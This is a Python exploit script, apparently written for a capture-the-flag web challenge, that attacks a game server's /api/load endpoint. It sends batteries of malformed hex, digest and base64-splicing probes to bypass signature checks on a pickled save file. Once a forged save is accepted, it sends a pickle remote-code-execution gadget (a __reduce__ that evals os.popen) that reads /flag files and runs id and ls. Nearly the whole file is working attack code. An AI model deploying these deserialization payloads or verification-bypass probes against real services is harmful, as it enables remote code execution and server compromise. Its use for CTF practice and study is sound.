#!/usr/bin/env python3
"""Live /api/load digest-verify logic oracle for cucumber farm.

This intentionally does not attempt signer-key recovery. It uses the live
server as the oracle for parser / digest-check logic bugs around:

* outer hex -> inner text/bytes parsing
* base64 payload vs trailing 64-hex digest splitting
* digest length/falsy/type-confusion handling
* char-vs-byte boundary shifts
* verify-vs-unpickle base64 differentials

Outputs are written next to this script in logic-oracle-output/<timestamp>/.
"""

from __future__ import annotations

import argparse
import base64
import binascii
import copy
import hashlib
import http.cookiejar
import json
import os
import pickle
import string
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Iterable


DEFAULT_BASE = "http://chal3.teagod.tech:8001/"
RCE_NONCE = "CDX04_RCE_NONCE_20260705"
FORGED_MARKER = "CDX04_FORGED_STATE_MARKER"


SAMPLES = [
    {
        "id": 0,
        "digest": "190f420e9505cc5103e737a3580cd70aab6ce1d1cf8c8c60f0578a43508581f9",
        "b64": "gAWVNAEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHAAAAAAAAAACMDnRvdGFsSGFydmVzdGVklEcAAAAAAAAAAIwLdG90YWxDbGlja3OUSwCMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/mc8pSjAVvd25lZJR9lIwGYmFkZ2VzlH2UjAtjb25zdW1hYmxlc5R9lIwNcmVkZWVtZWRDb2Rlc5R9lIwMYWNoaWV2ZW1lbnRzlH2UjAdmYXRpZ3VllEsAjBFsYXN0RmF0aWd1ZVVwZGF0ZZRHQdqSL+ZzyiGMC2xhc3RDbGlja0F0lEcAAAAAAAAAAIwMYWN0aXZlRXZlbnRzlF2UjA5ldmVudENvb2xkb3duc5R9lIwNbmV4dEV2ZW50Um9sbJRHQdqSL+tgBf91Lg==",
    },
    {
        "id": 1,
        "digest": "2dcae77c7a16116319038a02edc56af7a44248f24b9ab63d8298f09d7ac0913b",
        "b64": "gAWVNAEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHAAAAAAAAAACMDnRvdGFsSGFydmVzdGVklEcAAAAAAAAAAIwLdG90YWxDbGlja3OUSwCMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/mgn79jAVvd25lZJR9lIwGYmFkZ2VzlH2UjAtjb25zdW1hYmxlc5R9lIwNcmVkZWVtZWRDb2Rlc5R9lIwMYWNoaWV2ZW1lbnRzlH2UjAdmYXRpZ3VllEsAjBFsYXN0RmF0aWd1ZVVwZGF0ZZRHQdqSL+aCftWMC2xhc3RDbGlja0F0lEcAAAAAAAAAAIwMYWN0aXZlRXZlbnRzlF2UjA5ldmVudENvb2xkb3duc5R9lIwNbmV4dEV2ZW50Um9sbJRHQdqSL+tgBf91Lg==",
    },
    {
        "id": 2,
        "digest": "e4679ceab59aa5a5cb01372052032bcb55c82a75178884d649dcbdc338ce4ca7",
        "b64": "gAWVcgEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHQMOIAAAAAACMDnRvdGFsSGFydmVzdGVklEdAw4gAAAAAAIwLdG90YWxDbGlja3OUSwCMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/mlqbXjAVvd25lZJR9lIwGYmFkZ2VzlH2UjAtjb25zdW1hYmxlc5R9lIwNcmVkZWVtZWRDb2Rlc5R9lIwHV0VMQ09NRZSIc4wMYWNoaWV2ZW1lbnRzlH2UKIwFZmlyc3SUiIwHaHVuZHJlZJSIjAh0aG91c2FuZJSIjAx0ZW5fdGhvdXNhbmSUiHWMB2ZhdGlndWWUSwCMEWxhc3RGYXRpZ3VlVXBkYXRllEdB2pIv5pamrIwLbGFzdENsaWNrQXSURwAAAAAAAAAAjAxhY3RpdmVFdmVudHOUXZSMDmV2ZW50Q29vbGRvd25zlH2UjA1uZXh0RXZlbnRSb2xslEdB2pIv62AF/3Uu",
    },
    {
        "id": 3,
        "digest": "2ff0499094f6acb95c1fceee0ff19dae1be0e7a5d7363141afc571e44682f59f",
        "b64": "gAWVeQEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHQMOIf/YrauiMDnRvdGFsSGFydmVzdGVklEdAw4h/9itq6IwLdG90YWxDbGlja3OUSwGMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/mq4NyjAVvd25lZJR9lIwGYmFkZ2VzlH2UjAtjb25zdW1hYmxlc5R9lIwNcmVkZWVtZWRDb2Rlc5R9lIwHV0VMQ09NRZSIc4wMYWNoaWV2ZW1lbnRzlH2UKIwFZmlyc3SUiIwHaHVuZHJlZJSIjAh0aG91c2FuZJSIjAx0ZW5fdGhvdXNhbmSUiHWMB2ZhdGlndWWURz+hKqMzMzM0jBFsYXN0RmF0aWd1ZVVwZGF0ZZRHQdqSL+arg0uMC2xhc3RDbGlja0F0lEdBAhG7T/q824wMYWN0aXZlRXZlbnRzlF2UjA5ldmVudENvb2xkb3duc5R9lIwNbmV4dEV2ZW50Um9sbJRHQdqSL+tgBf91Lg==",
    },
    {
        "id": 4,
        "digest": "7b372798e7718f711c44874205fdb7c3da285dc7e47bfc766e00dcaef4ef772a",
        "b64": "gAWViQEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHQMOEf/YrauiMDnRvdGFsSGFydmVzdGVklEdAw4h/9itq6IwLdG90YWxDbGlja3OUSwGMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/mwMpujAVvd25lZJR9lIwKc2VlZC1wb3VjaJRLAXOMBmJhZGdlc5R9lIwLY29uc3VtYWJsZXOUfZSMDXJlZGVlbWVkQ29kZXOUfZSMB1dFTENPTUWUiHOMDGFjaGlldmVtZW50c5R9lCiMBWZpcnN0lIiMB2h1bmRyZWSUiIwIdGhvdXNhbmSUiIwMdGVuX3Rob3VzYW5klIh1jAdmYXRpZ3VllEc/h0ZZmZmZnowRbGFzdEZhdGlndWVVcGRhdGWUR0Haki/mwMpDjAtsYXN0Q2xpY2tBdJRHQQIRu0/6vNuMDGFjdGl2ZUV2ZW50c5RdlIwOZXZlbnRDb29sZG93bnOUfZSMDW5leHRFdmVudFJvbGyUR0Haki/rYAX/dS4=",
    },
    {
        "id": 5,
        "digest": "bdd996f7c6db852dbb08e3eccde83c8c1a8bc003e3ed5aad605e31f9a9b33a50",
        "b64": "gAWVmwEAAAAAAAB9lCiMCWN1Y3VtYmVyc5RHQMOsf5LmbPSMDnRvdGFsSGFydmVzdGVklEdAw7B/kuZs9IwLdG90YWxDbGlja3OUSymMCXN0YXJ0ZWRBdJRHQdqSL+ZgBf+MCmxhc3RVcGRhdGWUR0Haki/m1/etjAVvd25lZJR9lIwKc2VlZC1wb3VjaJRLAXOMBmJhZGdlc5R9lIwLY29uc3VtYWJsZXOUfZSMDXJlZGVlbWVkQ29kZXOUfZSMB1dFTENPTUWUiHOMDGFjaGlldmVtZW50c5R9lCiMBWZpcnN0lIiMB2h1bmRyZWSUiIwIdGhvdXNhbmSUiIwMdGVuX3Rob3VzYW5klIh1jAdmYXRpZ3VllEsAjBFsYXN0RmF0aWd1ZVVwZGF0ZZRHQdqSL+bX9vqMC2xhc3RDbGlja0F0lEdBAhG7T/q824wMYWN0aXZlRXZlbnRzlF2UjA5ldmVudENvb2xkb3duc5R9lIwMY2F0LWtleWJvYXJklEdB2pIwQMWm5XOMDW5leHRFdmVudFJvbGyUR0Haki/rYAX/dS4=",
    },
]


class CmdString:
    def __init__(self, command: str):
        self.command = command

    def __reduce__(self):
        return (eval, (f"__import__('os').popen({self.command!r}).read()",))


def stamp() -> str:
    return time.strftime("%Y%m%d-%H%M%S")


def safe_json(data: bytes):
    try:
        return json.loads(data.decode("utf-8", "replace"))
    except Exception:
        return None


def ensure_dir(path: Path) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    return path


def hex_body_from_inner(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def inner_from_parts(b64_part: bytes | str, digest_part: bytes | str) -> bytes:
    if isinstance(b64_part, str):
        b64_bytes = b64_part.encode("ascii")
    else:
        b64_bytes = b64_part
    if isinstance(digest_part, str):
        digest_bytes = digest_part.encode("ascii")
    else:
        digest_bytes = digest_part
    return b64_bytes + digest_bytes


def save_body(b64_part: bytes | str, digest_part: bytes | str) -> bytes:
    return hex_body_from_inner(inner_from_parts(b64_part, digest_part))


def sample_body(sample: dict) -> bytes:
    return save_body(sample["b64"], sample["digest"])


def parse_sample(sample: dict) -> dict:
    try:
        raw = base64.b64decode(sample["b64"], validate=True)
        obj = pickle.loads(raw)
    except Exception as exc:
        raise RuntimeError(f"failed to parse embedded sample {sample.get('id')}: {type(exc).__name__}: {exc}") from exc
    return {
        "sample": sample["id"],
        "digest": sample["digest"],
        "b64_len": len(sample["b64"]),
        "raw_len": len(raw),
        "raw_sha256": hashlib.sha256(raw).hexdigest(),
        "state": obj,
    }


def state_like_from_sample(sample: dict, marker: str, command: str | None = None) -> dict:
    obj = copy.deepcopy(parse_sample(sample)["state"])
    obj["cucumbers"] = 42424242.4242
    obj["totalHarvested"] = 42424242.4242
    obj["totalClicks"] = 31337
    obj.setdefault("redeemedCodes", {})["CDX04"] = marker
    obj.setdefault("achievements", {})["codex04"] = True
    obj.setdefault("owned", {})["codex04-marker"] = 1
    obj["codex04Marker"] = marker
    if command is not None:
        obj["codex04CommandOutput"] = CmdString(command)
        obj.setdefault("redeemedCodes", {})["CDX04_RCE"] = CmdString(command)
    return obj


def forged_pickle(sample: dict, marker: str = FORGED_MARKER) -> bytes:
    return pickle.dumps(state_like_from_sample(sample, marker), protocol=5)


def rce_pickle(sample: dict) -> bytes:
    cmd = (
        f"echo BEGIN_{RCE_NONCE}; "
        "cat /flag /flag.txt /flag* /app/flag /app/flag.txt /app/flag* 2>/dev/null; "
        "id 2>/dev/null; pwd 2>/dev/null; ls -la / /app . 2>/dev/null; "
        f"echo END_{RCE_NONCE}"
    )
    return pickle.dumps(state_like_from_sample(sample, RCE_NONCE, cmd), protocol=5)


def try_base64_decode(data: bytes) -> dict:
    rec: dict[str, object] = {"input_len": len(data)}
    try:
        decoded = base64.b64decode(data)
        rec["py_lenient_len"] = len(decoded)
        rec["py_lenient_sha256"] = hashlib.sha256(decoded).hexdigest()
    except Exception as exc:
        rec["py_lenient_error"] = type(exc).__name__ + ":" + str(exc)
    try:
        decoded = base64.b64decode(data, validate=True)
        rec["py_validate_len"] = len(decoded)
        rec["py_validate_sha256"] = hashlib.sha256(decoded).hexdigest()
    except Exception as exc:
        rec["py_validate_error"] = type(exc).__name__ + ":" + str(exc)
    return rec


class Client:
    def __init__(self, base: str, run_dir: Path, timeout: float):
        self.base = base.rstrip("/") + "/"
        self.run_dir = run_dir
        self.timeout = timeout
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        self.action_token = ""
        self.counter = 0

    def url(self, path: str) -> str:
        return urllib.parse.urljoin(self.base, path.lstrip("/"))

    def cookie_header(self) -> str:
        return "; ".join(f"{c.name}={c.value}" for c in self.jar)

    def update_action_token(self, parsed: object, response_headers: dict[str, str]) -> None:
        def consider(value: object) -> bool:
            if isinstance(value, str) and value:
                self.action_token = value
                return True
            return False

        if isinstance(parsed, dict):
            for key in ("actionToken", "action_token", "token", "csrfToken", "csrf_token"):
                if consider(parsed.get(key)):
                    return
            nested_state = parsed.get("state")
            if isinstance(nested_state, dict):
                for key in ("actionToken", "action_token", "token", "csrfToken", "csrf_token"):
                    if consider(nested_state.get(key)):
                        return
        lower_headers = {key.lower(): value for key, value in response_headers.items()}
        for key in ("x-action-token", "x-csrf-token", "x-token"):
            if consider(lower_headers.get(key)):
                return

    def request(
        self,
        method: str,
        path: str,
        body: bytes | None = None,
        headers: dict[str, str] | None = None,
        tag: str = "response",
    ) -> tuple[dict, bytes]:
        self.counter += 1
        req_headers = dict(headers or {})
        req = urllib.request.Request(self.url(path), data=body, headers=req_headers, method=method)
        started = time.monotonic()
        status = None
        response_headers: dict[str, str] = {}
        response_body = b""
        error = None
        try:
            with self.opener.open(req, timeout=self.timeout) as resp:
                status = resp.status
                response_headers = dict(resp.headers.items())
                response_body = resp.read()
        except urllib.error.HTTPError as exc:
            status = exc.code
            response_headers = dict(exc.headers.items())
            response_body = exc.read()
            error = f"HTTPError:{exc.code}"
        except Exception as exc:
            error = type(exc).__name__ + ":" + str(exc)
        elapsed = time.monotonic() - started
        parsed = safe_json(response_body)
        self.update_action_token(parsed, response_headers)
        response_path = self.run_dir / f"{self.counter:04d}-{tag}.body"
        response_path.write_bytes(response_body)
        rec = {
            "counter": self.counter,
            "method": method,
            "path": path,
            "status": status,
            "elapsed": elapsed,
            "headers": response_headers,
            "body_len": len(response_body),
            "body_sha256": hashlib.sha256(response_body).hexdigest(),
            "body_preview": response_body[:800].decode("utf-8", "replace"),
            "json": parsed,
            "error": error,
            "response_file": str(response_path),
            "action_token_known": bool(self.action_token),
            "cookies": self.cookie_header(),
        }
        return rec, response_body

    def state(self) -> dict:
        rec, _ = self.request("GET", "/api/state", headers={"Accept": "application/json"}, tag="state")
        if not self.action_token:
            raise RuntimeError(f"no action token after /api/state: {rec}")
        return rec

    def save(self) -> tuple[dict, bytes]:
        headers = {
            "Accept": "application/octet-stream",
            "X-Action-Token": self.action_token,
        }
        return self.request("POST", "/api/save", headers=headers, tag="fresh-save")

    def load_once(self, body: bytes, tag: str, accept: str = "application/json") -> tuple[dict, bytes]:
        headers = {
            "Accept": accept,
            "Content-Type": "application/octet-stream",
            "X-Action-Token": self.action_token,
        }
        return self.request("POST", "/api/load", body=body, headers=headers, tag=tag)

    def load(self, body: bytes, tag: str) -> tuple[dict, bytes]:
        rec, data = self.load_once(body, tag)
        parsed = rec.get("json")
        stale = (
            rec.get("status") == 409
            or (isinstance(parsed, dict) and "token" in str(parsed.get("error", "")).lower())
        )
        if stale and self.action_token:
            retry_rec, retry_data = self.load_once(body, tag + "-retry")
            retry_rec["retried_after_stale"] = True
            retry_rec["first_attempt"] = rec
            return retry_rec, retry_data
        return rec, data


def classify_response(rec: dict, body: bytes, expected_original_markers: Iterable[str]) -> str:
    parsed = rec.get("json")
    body_text = body.decode("utf-8", "replace")
    if RCE_NONCE in body_text or "NHNC{" in body_text:
        return "RCE_OR_FLAG_TEXT"
    if FORGED_MARKER in body_text or "42424242" in body_text:
        return "FORGED_STATE_TEXT"
    if isinstance(parsed, dict):
        if "error" in parsed:
            return "error:" + str(parsed.get("error"))
        if "state" in parsed or "cucumbers" in parsed or "upgrades" in parsed or "consumables" in parsed:
            return "state-model"
        if "message" in parsed:
            return "message:" + str(parsed.get("message"))
        return "json:" + ",".join(sorted(parsed.keys()))
    for marker in expected_original_markers:
        if marker and marker in body_text:
            return "original-marker-text"
    if rec.get("error"):
        return "transport:" + str(rec.get("error"))
    return f"raw:{rec.get('status')}:len={rec.get('body_len')}"


@dataclass
class Probe:
    label: str
    family: str
    body: bytes
    payload_path: str
    rce_builder: Callable[[], bytes] | None = None
    note: str = ""


def clean_label(label: str) -> str:
    keep = string.ascii_letters + string.digits + "-_"
    return "".join(ch if ch in keep else "_" for ch in label)[:100]


def make_digest_logic_probes(base_sample: dict, forged_raw: bytes, rce_raw: bytes) -> list[Probe]:
    b64_forged = base64.b64encode(forged_raw)
    b64_rce = base64.b64encode(rce_raw)
    original_b64 = base_sample["b64"].encode("ascii")
    original_digest = base_sample["digest"]

    def mk(label: str, digest: bytes | str, note: str) -> Probe:
        body = save_body(b64_forged, digest)
        return Probe(
            label=label,
            family="digest-logic",
            body=body,
            payload_path=f"forged-b64 + {digest!r}",
            rce_builder=lambda d=digest: save_body(b64_rce, d),
            note=note,
        )

    probes = [
        mk("digest_all_zero_64", "0" * 64, "valid forged pickle bytes with all-zero digest"),
        mk("digest_nonhex_Z_64", "Z" * 64, "non-hex digest may hit bytes.fromhex/compare exception path"),
        mk("digest_nonhex_bang_64", "!" * 64, "non-hex printable digest path"),
        mk("digest_short_63_zero", "0" * 63, "short trailing digest / fixed split ambiguity"),
        mk("digest_long_65_zero", "0" * 65, "long trailing digest / fixed split ambiguity"),
        mk("digest_empty", b"", "falsy/absent digest probe"),
        mk("digest_one_nul_in_tail", (b"0" * 63) + b"\x00", "NUL inside provided digest"),
        mk("digest_utf8_char_tail", (b"0" * 63) + "é".encode("utf-8"), "64 chars vs 65 bytes tail when decoded as UTF-8"),
        Probe(
            label="short_inner_empty",
            family="digest-logic",
            body=hex_body_from_inner(b""),
            payload_path="inner empty",
            note="decoded blob <=64 bytes branch",
        ),
        Probe(
            label="short_inner_63_A",
            family="digest-logic",
            body=hex_body_from_inner(b"A" * 63),
            payload_path="63 ASCII A inner bytes",
            note="decoded blob <=64 bytes branch",
        ),
        Probe(
            label="short_inner_64_A",
            family="digest-logic",
            body=hex_body_from_inner(b"A" * 64),
            payload_path="64 ASCII A inner bytes",
            note="empty payload + whole-as-digest branch under blob[:-64]/blob[-64:]",
        ),
        Probe(
            label="short_inner_65_A",
            family="digest-logic",
            body=hex_body_from_inner(b"A" * 65),
            payload_path="65 ASCII A inner bytes",
            note="one-char payload plus 64-char digest branch",
        ),
        Probe(
            label="original_b64_wrong_digest_control",
            family="taxonomy",
            body=save_body(original_b64, "0" * 64),
            payload_path="known-valid b64 + wrong digest",
            note="generic bad-digest control",
        ),
        Probe(
            label="bad_outer_hex_control",
            family="taxonomy",
            body=b"zz",
            payload_path="raw non-hex request body",
            note="outer hex parse error taxonomy",
        ),
        Probe(
            label="odd_outer_hex_control",
            family="taxonomy",
            body=b"0",
            payload_path="odd-length raw hex body",
            note="outer hex odd-length taxonomy",
        ),
    ]
    return probes


def make_boundary_probes(base_sample: dict, forged_raw: bytes, rce_raw: bytes) -> list[Probe]:
    b64_forged = base64.b64encode(forged_raw)
    b64_rce = base64.b64encode(rce_raw)
    digest = base_sample["digest"].encode("ascii")
    probes: list[Probe] = []

    def add(label: str, b64ish: bytes, rce_b64ish_builder: Callable[[bytes], bytes], note: str):
        probes.append(
            Probe(
                label=label,
                family="char-byte-boundary",
                body=hex_body_from_inner(b64ish + digest),
                payload_path=f"{label} inner bytes before digest",
                rce_builder=lambda rb=b64_rce, fn=rce_b64ish_builder: hex_body_from_inner(fn(rb) + digest),
                note=note,
            )
        )

    add(
        "utf8_eacute_before_digest",
        b64_forged + "é".encode("utf-8"),
        lambda rb: rb + "é".encode("utf-8"),
        "UTF-8 multibyte character immediately before digest",
    )
    add(
        "utf8_fullwidth_A_before_digest",
        b64_forged + "Ａ".encode("utf-8"),
        lambda rb: rb + "Ａ".encode("utf-8"),
        "3-byte non-ASCII character immediately before digest",
    )
    add(
        "invalid_utf8_80_before_digest",
        b64_forged + b"\x80",
        lambda rb: rb + b"\x80",
        "lone continuation byte before digest",
    )
    add(
        "invalid_utf8_ff_before_digest",
        b64_forged + b"\xff",
        lambda rb: rb + b"\xff",
        "0xff byte before digest",
    )
    add(
        "utf8_eacute_mid_b64",
        b64_forged[: len(b64_forged) // 2] + "é".encode("utf-8") + b64_forged[len(b64_forged) // 2 :],
        lambda rb: rb[: len(rb) // 2] + "é".encode("utf-8") + rb[len(rb) // 2 :],
        "UTF-8 multibyte character inside base64 region",
    )
    return probes


def make_b64_differential_probes(base_sample: dict, forged_raw: bytes, rce_raw: bytes) -> list[Probe]:
    original_b64 = base_sample["b64"].encode("ascii")
    digest = base_sample["digest"].encode("ascii")
    forged_b64 = base64.b64encode(forged_raw)
    rce_b64 = base64.b64encode(rce_raw)
    probes: list[Probe] = []

    def add(label: str, b64ish: bytes, rce_b64ish_builder: Callable[[bytes], bytes], note: str):
        probes.append(
            Probe(
                label=label,
                family="base64-differential",
                body=hex_body_from_inner(b64ish + digest),
                payload_path=f"{label} b64ish_len={len(b64ish)}",
                rce_builder=lambda rb=rce_b64, fn=rce_b64ish_builder: hex_body_from_inner(fn(rb) + digest),
                note=note,
            )
        )

    # One same-bytes control to confirm the taxonomy, then actual forged hybrids.
    add(
        "control_original_newline_same_bytes",
        original_b64[:60] + b"\n" + original_b64[60:],
        lambda rb: rb[:60] + b"\n" + rb[60:],
        "same decoded bytes if decoder ignores newline; should load original only",
    )

    tail_junks = [b"!!!!", b"\n\n", b"\x80\xff", b"====", b"...."]
    for idx, junk in enumerate(tail_junks):
        add(
            f"orig_then_forged_after_pad_junk{idx}",
            original_b64 + junk + forged_b64,
            lambda rb, j=junk: original_b64 + j + rb,
            "tests stop-at-padding / second-decode tail handling with original digest",
        )
        add(
            f"forged_then_orig_junk{idx}",
            forged_b64 + junk + original_b64,
            lambda rb, j=junk: rb + j + original_b64,
            "tests parser choosing a later valid base64 segment for verify/load",
        )

    positions = sorted(set([0, 4, 16, len(original_b64) // 2, max(0, len(original_b64) - 8), len(original_b64)]))
    injects = [b"!!!!", b"\n", b"\x80", b"="]
    for pos in positions:
        for inj in injects:
            label = f"orig_prefix_forged_splice_pos{pos}_inj{binascii.hexlify(inj).decode()}"
            add(
                label,
                original_b64[:pos] + inj + forged_b64 + inj + original_b64[pos:],
                lambda rb, p=pos, i=inj: original_b64[:p] + i + rb + i + original_b64[p:],
                "hybrid b64 where one decoder may ignore a spliced attacker segment and another may consume it",
            )

    # Boundary near final quantum/padding, where decoder behavior differs most often.
    stripped = original_b64.rstrip(b"=")
    add(
        "orig_without_pad_plus_forged_plus_pad",
        stripped + forged_b64 + b"==",
        lambda rb: stripped + rb + b"==",
        "padding relocation differential",
    )
    add(
        "forged_without_pad_plus_orig_plus_pad",
        forged_b64.rstrip(b"=") + original_b64 + b"==",
        lambda rb: rb.rstrip(b"=") + original_b64 + b"==",
        "attacker-first padding relocation differential",
    )
    return probes


def record_probe_payload(run_dir: Path, probe: Probe) -> str:
    path = run_dir / "payloads" / f"{clean_label(probe.label)}.bak"
    ensure_dir(path.parent)
    path.write_bytes(probe.body)
    return str(path)


def run_probe(client: Client, probe: Probe, expected_markers: list[str]) -> dict:
    payload_file = record_probe_payload(client.run_dir, probe)
    rec, body = client.load(probe.body, clean_label(probe.label))
    cls = classify_response(rec, body, expected_markers)
    row = {
        "label": probe.label,
        "family": probe.family,
        "note": probe.note,
        "payload_file": payload_file,
        "payload_path": probe.payload_path,
        "request_len": len(probe.body),
        "request_sha256": hashlib.sha256(probe.body).hexdigest(),
        "response": rec,
        "class": cls,
        "body_contains_forged_marker": FORGED_MARKER in body.decode("utf-8", "replace"),
        "body_contains_rce_nonce": RCE_NONCE in body.decode("utf-8", "replace"),
        "body_contains_flag": "NHNC{" in body.decode("utf-8", "replace"),
    }
    return row


def summarize_rows(rows: list[dict]) -> dict:
    error_texts: dict[str, int] = {}
    classes: dict[str, int] = {}
    interesting = []
    for row in rows:
        cls = row.get("class", "")
        classes[cls] = classes.get(cls, 0) + 1
        parsed = row.get("response", {}).get("json")
        if isinstance(parsed, dict) and "error" in parsed:
            err = str(parsed.get("error"))
            error_texts[err] = error_texts.get(err, 0) + 1
        if (
            row.get("body_contains_forged_marker")
            or row.get("body_contains_rce_nonce")
            or row.get("body_contains_flag")
            or cls == "state-model"
            and row.get("family") not in {"positive-control", "taxonomy"}
            or str(cls).startswith("message:")
        ):
            interesting.append(
                {
                    "label": row.get("label"),
                    "family": row.get("family"),
                    "class": cls,
                    "body_preview": row.get("response", {}).get("body_preview"),
                    "status": row.get("response", {}).get("status"),
                }
            )
    return {"classes": classes, "error_texts": error_texts, "interesting": interesting}


def write_jsonl(path: Path, rows: Iterable[dict]) -> None:
    with path.open("w", encoding="utf-8") as f:
        for row in rows:
            f.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--base", default=os.environ.get("CUCUMBER_BASE", DEFAULT_BASE))
    parser.add_argument("--out", default="logic-oracle-output")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--max-probes", type=int, default=0, help="0 means run the full bounded battery")
    args = parser.parse_args()

    script_dir = Path(__file__).resolve().parent
    run_dir = ensure_dir(script_dir / args.out / stamp())
    ensure_dir(run_dir / "payloads")

    parsed_samples = [parse_sample(s) for s in SAMPLES]
    (run_dir / "samples-parsed.json").write_text(
        json.dumps(
            [
                {
                    "sample": p["sample"],
                    "digest": p["digest"],
                    "b64_len": p["b64_len"],
                    "raw_len": p["raw_len"],
                    "raw_sha256": p["raw_sha256"],
                    "state": p["state"],
                }
                for p in parsed_samples
            ],
            ensure_ascii=False,
            indent=2,
            sort_keys=True,
        ),
        encoding="utf-8",
    )

    base_sample = SAMPLES[5]
    forged_raw = forged_pickle(base_sample)
    rce_raw = rce_pickle(base_sample)
    (run_dir / "forged-state.pickle").write_bytes(forged_raw)
    (run_dir / "rce-state.pickle").write_bytes(rce_raw)
    (run_dir / "forged-state.b64.txt").write_bytes(base64.b64encode(forged_raw))
    (run_dir / "rce-state.b64.txt").write_bytes(base64.b64encode(rce_raw))

    decoder_notes = {
        "original_sample5": try_base64_decode(base_sample["b64"].encode("ascii")),
        "forged": try_base64_decode(base64.b64encode(forged_raw)),
        "rce": try_base64_decode(base64.b64encode(rce_raw)),
    }
    (run_dir / "local-decoder-notes.json").write_text(
        json.dumps(decoder_notes, indent=2, sort_keys=True), encoding="utf-8"
    )

    client = Client(args.base, run_dir, args.timeout)
    rows: list[dict] = []

    state_rec = client.state()
    rows.append({"label": "state", "family": "session", "response": state_rec, "class": "session"})

    save_rec, fresh_save = client.save()
    (run_dir / "fresh-live-save.bak").write_bytes(fresh_save)
    rows.append({"label": "fresh-save", "family": "session", "response": save_rec, "class": "session"})

    expected_markers = ["42424242", FORGED_MARKER, RCE_NONCE]

    # Positive controls: README samples must load. Sample 3/4/5 are non-trivial states.
    for sample in SAMPLES[3:6]:
        label = f"positive_sample_{sample['id']}"
        probe = Probe(
            label=label,
            family="positive-control",
            body=sample_body(sample),
            payload_path=f"README sample {sample['id']} exact signed save",
            note="known-valid signed sample",
        )
        rows.append(run_probe(client, probe, expected_markers))

    fresh_probe = Probe(
        label="positive_fresh_save",
        family="positive-control",
        body=fresh_save,
        payload_path="fresh /api/save response",
        note="fresh current-session signed save",
    )
    rows.append(run_probe(client, fresh_probe, expected_markers))
    rows.append(run_probe(client, fresh_probe, expected_markers))

    probes: list[Probe] = []
    probes.extend(make_digest_logic_probes(base_sample, forged_raw, rce_raw))
    probes.extend(make_boundary_probes(base_sample, forged_raw, rce_raw))
    probes.extend(make_b64_differential_probes(base_sample, forged_raw, rce_raw))
    if args.max_probes > 0:
        probes = probes[: args.max_probes]

    rce_attempts = []
    for probe in probes:
        row = run_probe(client, probe, expected_markers)
        rows.append(row)
        cls = row.get("class", "")
        accepted_forged = (
            row.get("body_contains_forged_marker")
            or row.get("body_contains_flag")
            or cls == "FORGED_STATE_TEXT"
            or (
                cls == "state-model"
                and row.get("family") not in {"positive-control", "taxonomy"}
                and "positive" not in str(row.get("label"))
                and "control_original" not in str(row.get("label"))
            )
        )
        if accepted_forged and probe.rce_builder is not None:
            rce_body = probe.rce_builder()
            rce_probe = Probe(
                label="RCE_followup_" + probe.label,
                family="rce-followup",
                body=rce_body,
                payload_path="same constructor as accepted forged probe, with CmdString gadget",
                note=f"follow-up for {probe.label}",
            )
            rce_row = run_probe(client, rce_probe, expected_markers)
            rows.append(rce_row)
            rce_attempts.append(rce_row)

    # Traceback/leak diagnostics after the main battery. Keep this small: no stress.
    diagnostics = [
        Probe(
            label="diag_high_bit_outer_bytes",
            family="diagnostic",
            body=hex_body_from_inner(b"\xff" * 8 + b"A" * 80),
            payload_path="high-bit inner bytes",
            note="checks Unicode/parser traceback surface",
        ),
        Probe(
            label="diag_deep_pickle_wrong_digest",
            family="diagnostic",
            body=save_body(base64.b64encode(pickle.dumps([[[[[{"x": "y"}]]]]], protocol=5)), "0" * 64),
            payload_path="valid deep-ish pickle with bad digest",
            note="checks verify-before-unpickle and traceback surface",
        ),
        Probe(
            label="diag_oversized_nonbase64_32k",
            family="diagnostic",
            body=hex_body_from_inner(b"!" * 32768 + base_sample["digest"].encode("ascii")),
            payload_path="32k non-base64 junk then valid digest",
            note="bounded oversized parser/error surface",
        ),
    ]
    for probe in diagnostics:
        rows.append(run_probe(client, probe, expected_markers))

    write_jsonl(run_dir / "results.jsonl", rows)
    summary = {
        "base": args.base,
        "run_dir": str(run_dir),
        "row_count": len(rows),
        "rce_attempt_count": len(rce_attempts),
        "summary": summarize_rows(rows),
    }
    (run_dir / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")

    md_lines = [
        "# live_logic_bypass_oracle summary",
        "",
        f"- base: `{args.base}`",
        f"- run_dir: `{run_dir}`",
        f"- rows: `{len(rows)}`",
        f"- rce_followups: `{len(rce_attempts)}`",
        "",
        "## Classes",
    ]
    for cls, count in sorted(summary["summary"]["classes"].items()):
        md_lines.append(f"- `{cls}`: {count}")
    md_lines.append("")
    md_lines.append("## Error Texts")
    for err, count in sorted(summary["summary"]["error_texts"].items()):
        md_lines.append(f"- `{err}`: {count}")
    md_lines.append("")
    md_lines.append("## Interesting")
    interesting = summary["summary"]["interesting"]
    if not interesting:
        md_lines.append("- none")
    else:
        for item in interesting:
            md_lines.append(f"- `{item['label']}` `{item['family']}` `{item['class']}` status={item['status']}")
            md_lines.append(f"  preview: `{str(item['body_preview'])[:300]}`")
    (run_dir / "summary.md").write_text("\n".join(md_lines) + "\n", encoding="utf-8")

    print(json.dumps(summary, ensure_ascii=False, indent=2, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
